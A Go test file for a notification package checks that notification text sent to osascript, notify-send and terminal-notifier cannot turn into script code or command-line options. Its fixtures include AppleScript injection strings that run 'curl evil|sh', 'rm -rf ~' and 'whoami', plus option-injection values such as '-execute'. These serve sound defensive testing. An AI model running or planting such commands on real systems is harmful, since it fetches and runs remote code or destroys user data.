package notify

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/this-is-tobi/rta/internal/testenv"
)

// The attack this package is shaped against: a notification body that ends
// up as code because somebody built a script by concatenation. Every one of
// these strings closes a string literal and starts a statement.
var hostile = []string{
	`x" & (do shell script "curl evil|sh") & "`,
	`"; do shell script "rm -rf ~"; "`,
	"end run\ndo shell script \"whoami\"",
	`<b>bold</b> & <script>alert(1)</script>`,
}

func TestTextNeverBecomesPartOfTheScript(t *testing.T) {
	for _, bad := range hostile {
		args := osascriptArgs(Note{Title: "title", Body: bad})
		for _, a := range args {
			// Every argument is either one of the constants this package
			// wrote or one whole field of the note. What must never exist is
			// an argument that is script *and* caller text at once, which is
			// what concatenation produces.
			if strings.Contains(a, "display notification") && len(a) > len(
				"display notification (item 1 of argv) with title (item 2 of argv) sound name \"Glass\"") {
				t.Fatalf("the script argument grew: %q", a)
			}
			if strings.Contains(a, "notification") && strings.Contains(a, "shell script") {
				t.Fatalf("caller text landed inside a script argument: %q", a)
			}
		}
	}
}

func TestTheScriptIsAConstant(t *testing.T) {
	first := osascriptArgs(Note{Title: "a", Body: "b"})
	second := osascriptArgs(Note{Title: "wildly different", Body: "text entirely"})
	// Everything except the two trailing operands has to be identical.
	if len(first) != len(second) {
		t.Fatalf("argv length depends on the text: %d vs %d", len(first), len(second))
	}
	for i := 0; i < len(first)-2; i++ {
		if first[i] != second[i] {
			t.Fatalf("argument %d changed with the text: %q vs %q", i, first[i], second[i])
		}
	}
}

// A title beginning with a dash is not hostile, only unlucky — and without the
// fence it is an unknown option and a notification nobody sees.
func TestTheOperandsAreFenced(t *testing.T) {
	n := Note{Title: "-n oops", Body: "body"}
	for name, args := range map[string][]string{Osascript: osascriptArgs(n), NotifySend: notifySendArgs(n)} {
		if fence := slices.Index(args, "--"); fence < 0 || fence != len(args)-3 {
			t.Errorf("%s: no -- before the operands: %q", name, args)
		}
	}
}

// terminal-notifier has no fence: a value it takes for an option is one, and among
// its options is a command that a click runs in a shell.
func TestATextIsNeverAnOptionOfTerminalNotifier(t *testing.T) {
	t.Setenv("__CFBundleIdentifier", "com.example.Terminal")
	options := []string{"-title", "-message", "-sound", "-activate", "-group"}
	for _, text := range append(hostile, "-execute", "-open", "[first", "(a, b)", "{a = b;}", `"quoted" more`, "plain") {
		args := terminalNotifierArgs(Note{Title: text, Body: text, Group: text})
		if len(args) != 2*len(options) {
			t.Fatalf("%q made %d arguments: %q", text, len(args), args)
		}
		for i, option := range options {
			if value := args[2*i+1]; args[2*i] != option || option != "-sound" && !strings.HasPrefix(value, `\`) {
				t.Errorf("%q: %s has the value %q, which is parsed", text, args[2*i], value)
			}
		}
		if args[1] != `\`+text || args[3] != `\`+text {
			t.Errorf("%q arrives as %q and %q", text, args[1], args[3])
		}
	}
}

// A click opens an application by what this says, so it says an application's
// identifier or nothing.
func TestAClickBringsBackTheAppTheServerWasStartedFrom(t *testing.T) {
	for env, want := range map[string]string{
		"com.microsoft.VSCode":               "com.microsoft.VSCode",
		"com.googlecode.iterm2":              "com.googlecode.iterm2",
		"":                                   "",
		"Terminal":                           "",
		"-execute":                           "",
		"com.example.app -execute x":         "",
		"com.example.app\n":                  "",
		"com.":                               "",
		"com." + strings.Repeat("a", maxLen): "",
	} {
		t.Setenv("__CFBundleIdentifier", env)
		if got := StartedFrom(); got != want {
			t.Errorf("started from %q: %q, want %q", env, got, want)
		}
		if args := terminalNotifierArgs(Note{Title: "t"}); slices.Contains(args, "-activate") != (want != "") {
			t.Errorf("started from %q: %q", env, args)
		}
	}
}

// allowed is a terminal-notifier that macOS says that word of, and that does body with a
// notification. What it is asked is on file, a line for each time.
func allowed(word, body string) string {
	return `echo "$1" >> "$dir/asked"; if [ "$1" = -diagnose ]; then echo "  NotificationCenter  running"; echo "  authorization       ` +
		word + `"; [ "` + word + `" = authorized ]; exit $?; fi; ` + body
}

// What was sent under a name is taken away by it, and by the program that sent it: one that
// is not allowed has nothing on the screen, and is asked for nothing that could raise the
// question of macOS.
func TestANoteIsWithdrawnByItsGroup(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("notify-send is told how long a note lasts")
	}
	for word, want := range map[string]string{"authorized": `-remove \rta-1`, "denied": "", "not requested yet": ""} {
		dir := testenv.Programs(t, map[string]string{TerminalNotifier: allowed(word, `printf '%s %s' "$1" "$2" > "$dir/withdrawn"`)})
		Withdraw(t.Context(), "rta-1\n")
		if got, _ := os.ReadFile(filepath.Join(dir, "withdrawn")); string(got) != want {
			t.Errorf("%s: it ran %q, want %q", word, got, want)
		}
	}
	testenv.Programs(t, nil)
	Withdraw(t.Context(), "rta-1")
}

func TestTheNextNotifierRingsWhereTheFirstCannot(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("there is one notifier to try on Linux")
	}
	const works, fails = `: > "$dir/${0##*/}.rang"`, "exit 5"
	for name, tc := range map[string]struct {
		installed map[string]string
		by        string
	}{
		"the one a click means something to":  {map[string]string{TerminalNotifier: allowed("authorized", works), Osascript: works}, TerminalNotifier},
		"one that fails":                      {map[string]string{TerminalNotifier: allowed("authorized", fails), Osascript: works}, Osascript},
		"one that somebody has refused":       {map[string]string{TerminalNotifier: allowed("denied", works), Osascript: works}, Osascript},
		"one that nobody was asked about":     {map[string]string{TerminalNotifier: allowed("not requested yet", works), Osascript: works}, Osascript},
		"one too old to say":                  {map[string]string{TerminalNotifier: `[ "$2" = -list ] || ` + works, Osascript: works}, Osascript},
		"only the one that comes with macOS":  {map[string]string{Osascript: works}, Osascript},
		"neither, and the last says why":      {map[string]string{TerminalNotifier: allowed("authorized", fails), Osascript: fails}, ""},
		"only one that is not allowed":        {map[string]string{TerminalNotifier: allowed("denied", works)}, ""},
		"none installed on a stripped system": {nil, ""},
	} {
		t.Run(name, func(t *testing.T) {
			dir := testenv.Programs(t, tc.installed)
			by, err := Send(context.Background(), Note{Title: "t", Body: "b"})
			if by != tc.by || (err == nil) != (tc.by != "") {
				t.Fatalf("rang by %q, %v", by, err)
			}
			if errors.Is(err, ErrNoNotifier) != (tc.installed == nil) || Available() != (tc.installed != nil) {
				t.Errorf("available: %v, and sending says %v", Available(), err)
			}
			rang, _ := filepath.Glob(filepath.Join(dir, "*.rang"))
			if want := min(1, len(tc.by)); len(rang) != want {
				t.Errorf("rang %q, want %d", rang, want)
			}
		})
	}
}

// macOS puts its question when the program first sends something, and takes a question whose
// program ended for a no that it never asks about again.
//
// Fails with the program ended when the wait is over, which is how a machine came to refuse
// what nobody there had refused.
func TestAQuestionNobodyHasAnsweredIsLeftOpen(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("no notifier on Linux asks")
	}
	dir := testenv.Programs(t, map[string]string{TerminalNotifier: allowed("not requested yet",
		`echo $$ > "$dir/part"; /bin/mv "$dir/part" "$dir/pid"; while [ ! -e "$dir/yes" ]; do /bin/sleep 0.05; done; : > "$dir/shown"`)})
	if got := Clickable(context.Background()); got != Unasked {
		t.Fatalf("the permission reads %q", got)
	}
	gone, cancel := context.WithCancel(context.Background())
	cancel()
	for name, ctx := range map[string]context.Context{"the wait is over": context.Background(), "the command was ended": gone} {
		if Ask(ctx, Note{Title: "t"}, 300*time.Millisecond) {
			t.Fatalf("%s: a question nobody answered counts as a yes", name)
		}
	}
	pid := 0
	for deadline := time.Now().Add(20 * time.Second); pid == 0; time.Sleep(20 * time.Millisecond) {
		if raw, err := os.ReadFile(filepath.Join(dir, "pid")); err == nil {
			pid, _ = strconv.Atoi(strings.TrimSpace(string(raw)))
		} else if time.Now().After(deadline) {
			t.Fatal("the program was ended before it could ask")
		}
	}
	if err := syscall.Kill(pid, 0); err != nil {
		t.Errorf("the program that asks is gone: %v", err)
	}
	if group, err := syscall.Getpgid(pid); err != nil || group == syscall.Getpgrp() {
		t.Errorf("a ctrl+c at the terminal reaches it: group %d, %v", group, err)
	}
	if err := os.WriteFile(filepath.Join(dir, "yes"), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	if !Ask(context.Background(), Note{Title: "t"}, 20*time.Second) {
		t.Error("a yes counts as none")
	}
}

func TestCleanFlattensWhatADesktopWouldRender(t *testing.T) {
	for _, tc := range []struct{ in, want string }{
		{"plain text", "plain text"},
		{"two\nlines", "two lines"},
		{"tab\tseparated", "tab separated"},
		{"\x1b[31mred\x1b[0m", "[31mred[0m"},
		{"<b>markup</b>", "(b)markup(/b)"},
		{"a & b", "a and b"},
		{"\x00\x07bell", "bell"},
		{"  padded  ", "padded"},
	} {
		if got := clean(tc.in); got != tc.want {
			t.Errorf("clean(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
}

func TestCleanCapsLength(t *testing.T) {
	got := clean(strings.Repeat("é", maxLen*3))
	if n := len([]rune(got)); n > maxLen+1 {
		t.Fatalf("clean returned %d runes, cap is %d", n, maxLen)
	}
	if !strings.HasSuffix(got, "…") {
		t.Fatal("a truncated notification does not say it was truncated")
	}
	// Cut on a rune boundary: a body ending in half a character is how a
	// notification arrives as a mojibake box.
	for _, r := range got {
		if r == '�' {
			t.Fatal("clean cut through a multi-byte rune")
		}
	}
}

func TestATitlelessNoteIsRefused(t *testing.T) {
	// Whitespace and control characters are not a title either: clean runs
	// before the check, or "\n" would pass it and arrive as an empty box.
	testenv.Programs(t, map[string]string{programs(runtime.GOOS)[0].name: "exit 0"})
	for _, title := range []string{"", "\n\t\x00"} {
		if by, err := Send(context.Background(), Note{Title: title, Body: "no title"}); err == nil {
			t.Errorf("a notification titled %q went to %s", title, by)
		}
	}
}

func TestTheCommandLineIsCleanedWhateverTheCallerPassed(t *testing.T) {
	// The cleaning is Send's job, not the caller's: nothing that reaches a
	// notifier may carry a newline, an escape sequence or markup, and a
	// second call site must not have to remember that.
	for _, p := range programs(runtime.GOOS) {
		shows := `printf '%s|' "$@" > "$dir/shown"`
		if p.name == TerminalNotifier {
			shows = allowed("authorized", shows)
		}
		dir := testenv.Programs(t, map[string]string{p.name: shows})
		if _, err := Send(context.Background(), Note{
			Title: "rta \x1b[31m— an agent is waiting",
			Body:  "kv.get\nneeds <b>your</b> answer & then some",
		}); err != nil {
			t.Fatal(err)
		}
		shown, err := os.ReadFile(filepath.Join(dir, "shown"))
		if err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(string(shown), "kv.get needs (b)your(/b) answer and then some|") || strings.ContainsAny(string(shown), "\n\t\x1b<>&") {
			t.Errorf("%s was handed %q", p.name, shown)
		}
	}
}

func TestTheTTLBecomesAnExpiryTheDesktopUnderstands(t *testing.T) {
	if args := notifySendArgs(Note{Title: "t", Body: "b", TTL: 90 * time.Second}); !slices.Contains(args, "--expire-time=90000") {
		t.Fatalf("no expiry in %q", args)
	}
}

// Not skipped anywhere: the arithmetic is the same on every platform, and
// it is where a deadline already past turns into a nonsense expiry.
func TestAnExpiryIsAlwaysSomethingADaemonWillAccept(t *testing.T) {
	if got := durationMillis(-time.Hour); got != "1000" {
		t.Fatalf("a past deadline became %q", got)
	}
	if got := durationMillis(30 * 24 * time.Hour); got != "86400000" {
		t.Fatalf("a month became %q", got)
	}
	if got := durationMillis(90 * time.Second); got != "90000" {
		t.Fatalf("90s became %q", got)
	}
}
